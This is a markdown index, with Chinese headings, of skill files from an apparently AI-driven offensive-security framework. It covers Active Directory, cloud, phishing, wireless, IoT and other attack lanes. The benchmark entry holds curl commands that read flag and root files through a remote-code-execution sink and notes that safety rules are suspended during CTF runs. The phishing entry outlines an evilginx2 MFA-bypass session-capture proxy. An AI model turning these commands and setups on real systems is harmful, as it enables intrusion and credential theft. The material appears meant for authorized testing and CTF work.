# Decepticon 战术层 · misc（14 张）

> 蒸馏自 BitterSecurity/Decepticon `skills/` 目录。每节保留触发条件、章节骨架与首条可执行命令。


## ad-overview
**用途**: Active Directory attack lane — BloodHound ingestion, Kerberoasting, ADCS ESC scanning, DCSync, LAPS extraction.
**触发词**: active directory ad attack lane overview routing bloodhound kerberoast adcs dcsync laps domain compromise
**章节**: Playbooks | Collection prerequisites and analysis
<!-- src: standard/ad/SKILL.md · 2493B -->

## analyst-overview
**用途**: Root pointer for the analyst's vulnerability research playbooks and catalog of vuln-class and chain-building skills.
**触发词**: analyst overview vulnerability research playbook catalog chain building routing iteration start
**章节**: Taint / source-review playbooks | Research expansion playbooks | Chain playbooks | Technique selection
<!-- src: standard/analyst/SKILL.md · 3622B -->

## benchmark
**用途**: Benchmark mode marker — engagement objective is flag capture. Generic engagement rules apply unchanged.
**触发词**: benchmark, ctf, challenge, flag capture
**章节**: Suspended CRITICAL_RULES under benchmark mode | SHORT-CIRCUIT — flag/credential found | Flag-path sweep (after RCE confirmed) | Tag → Skill Routing Table (BENCHMARK FAST-PATH) | What this skill is NOT
```bash
# CTF flag-path conventions — XBOW / picoCTF / HackTheBox / TryHackMe overlap.
for f in /opt/flag.txt /flag /flag.txt /root/flag.txt /root/flag \
         /home/*/flag.txt /home/*/flag /tmp/flag.txt /tmp/flag \
         /var/www/flag.txt /var/www/html/flag.txt /srv/flag.txt /srv/flag; do
  result=$(curl -s "http://<TARGET>/<RCE_SINK>?cmd=cat+$f" 2>/dev/null | head -5)
  [ -n "$result" ] && echo "=== $f ===" && echo "$result"
done | tee /tmp/flag_sweep.txt
head -50 /tmp/flag_sweep.txt
# Broad flag-filename find (when path is non-standard)
curl -s "http://<TARGET>/<RCE_SINK>?cmd=find+/+-type+f+\(-name+'flag*'-o+-name+'FLAG*'\)+-not+-path+'/proc/*'+-not+-path+'/sys/*'+2>/dev/null" \
```
```bash
grep -hoE '(FLAG|flag|CTF)\{[^}]+\}' /tmp/flag_sweep.txt /tmp/find_flag.txt | sort -u
```
<!-- src: benchmark/SKILL.md · 6096B -->

## cloud-overview
**用途**: Cloud exploitation lane — AWS IAM privesc, S3 takeover, k8s RBAC abuse, Terraform state leaks, cloud metadata pivoting.
**触发词**: cloud aws gcp azure iam s3 kubernetes k8s terraform metadata imds privesc lane overview routing
**章节**: Playbooks | Workflow (authenticated engagement) | Workflow (post-SSRF)
<!-- src: standard/cloud/SKILL.md · 1600B -->

## contracts-overview
**用途**: Smart contract audit lane — Solidity/EVM pattern scanner, Slither ingestion, Foundry PoC generation, DeFi attack playbooks.
**触发词**: smart contract solidity evm slither foundry defi audit lane overview routing
**章节**: Playbooks | Workflow | Default severity floor
<!-- src: standard/contracts/SKILL.md · 2360B -->

## dfir-overview
**用途**: >
**触发词**: dfir validation sigma yara volatility plaso memory dump event log forensic artifact detection rule blue team
**章节**: Playbooks | Detection validation | Tools sandbox | Why this is differentiating
<!-- src: standard/dfir/SKILL.md · 3439B -->

## ics-overview
**用途**: >
**触发词**: ics ot industrial control modbus bacnet s7comm dnp3 opcua plc hmi scada safety-critical operational technology
**章节**: Hard rules | Playbooks | Protocol assessment | Detection gap | Out of scope by default
<!-- src: standard/ics/SKILL.md · 4275B -->

## iot-overview
**用途**: >
**触发词**: iot embedded linux rtos uart jtag swd firmware binwalk filesystem bootloader ble zigbee z-wave lorawan sub-ghz wireless
**章节**: Playbooks | Workflow | Hardware bench tools (sandbox tools) | Safety
<!-- src: standard/iot/SKILL.md · 3518B -->

## mobile-overview
**用途**: >
**触发词**: mobile android ios apk aab ipa jadx apktool frida objection ssl pinning bypass root jailbreak detection deep link url scheme exported component ipc webview biometric face id touch id
**章节**: Playbooks — Android | Playbooks — iOS | Cross-platform | Workflow | Tools sandbox
<!-- src: standard/mobile/SKILL.md · 4053B -->

## osint-overview
**用途**: >
**触发词**: osint passive reconnaissance maltego shodan censys hunter breach data github code search wayback machine certificate transparency bgp asn outbound only bug bounty
**章节**: Playbooks | Passive analysis | Network policy | Why split from Recon
```
[osint-operator container] → outbound to: shodan.io, api.censys.io,
                              api.hunter.io, api.github.com,
                              crt.sh, archive.org, hibp/api/v3,
                              maltego.com, etherscan.io, ...
                              NO outbound to the engagement target.
```
<!-- src: standard/osint/SKILL.md · 4032B -->

## phishing-overview
**用途**: >
**触发词**: phishing, social engineering, initial access, gophish, evilginx2, mfa bypass, lure, pretext, o365 oauth, lookalike domain, deconfliction
**章节**: Playbooks | Infrastructure pattern | Deconfliction (mandatory) | Failsafe
```
[Target inbox] -> [NGiNX reverse proxy on attacker domain]
                  ├─ /login   → evilginx2 phishlet (MFA bypass + session capture)
                  └─ /landing → GoPhish (campaign tracking + analytics)
```
<!-- src: standard/phisher/SKILL.md · 3143B -->

## reverser-overview
**用途**: Root pointer for the binary reversing lane. Covers triage, Radare2 fallback, string extraction, packer unpacking, virtualized protectors, symbol risk, ROP, Ghidra deep analysis, and firmware extraction.
**触发词**: reverser binary reversing triage strings packer unpack rop ghidra firmware VMProtect VMP2 Themida virtualized protectors overview routing
**章节**: Playbooks | Workflow
<!-- src: standard/reverser/SKILL.md · 3326B -->

## supply-chain-overview
**用途**: >
**触发词**: supply chain typosquat dependency confusion gh actions secret oauth app impersonation internal mirror poisoning vendor portal
**章节**: Playbooks | Dry-run mode | GitHub Actions attack surface | Detection references | Out of scope
<!-- src: standard/supply-chain/SKILL.md · 4021B -->

## wireless-overview
**用途**: >
**触发词**: Wi-Fi, 802.11, WPA2, WPA3, EAP, enterprise, evil-twin, deauth, WPS, PSK, SAE, wireless attack, airspace, WLAN, rogue AP
**章节**: Playbook table | Hardware mode pointer | Crypto-mode decision tree | KG node contract | OPSEC posture cross-reference
```
mode = plan/roe.json:machine_enforcement.wireless.mode
  "in_sandbox"  → USB passthrough, monitor mode inside Kali
  "dropbox"     → ssh <dropbox> -- '<cmd>' for every wireless op
  "none"        → refuse, return outcome=blocked
```
```
airodump-ng --write-interval 1 --output-format csv ...
Read the ENC/CIPHER/AUTH columns:
  ENC=WPA2, AUTH=PSK          → wpa2-psk
  ENC=WPA3, AUTH=SAE          → wpa3-sae
  ENC=WPA2+WPA3, AUTH=SAE+PSK → wpa3-sae (transition-mode downgrade path)
  AUTH=MGT / 802.1X            → wpa-enterprise-eap
  WPS column non-empty          → wps-pixie-dust (run in parallel with PSK path)
  Open / no credential needed  → evil-twin-karma (KARMA/portal capture)
After selecting the primary leaf, always check:
  - deauth-pmf: needed if Path B (four-way) is chosen OR as standalone PMF finding
```
<!-- src: standard/wireless/SKILL.md · 3902B -->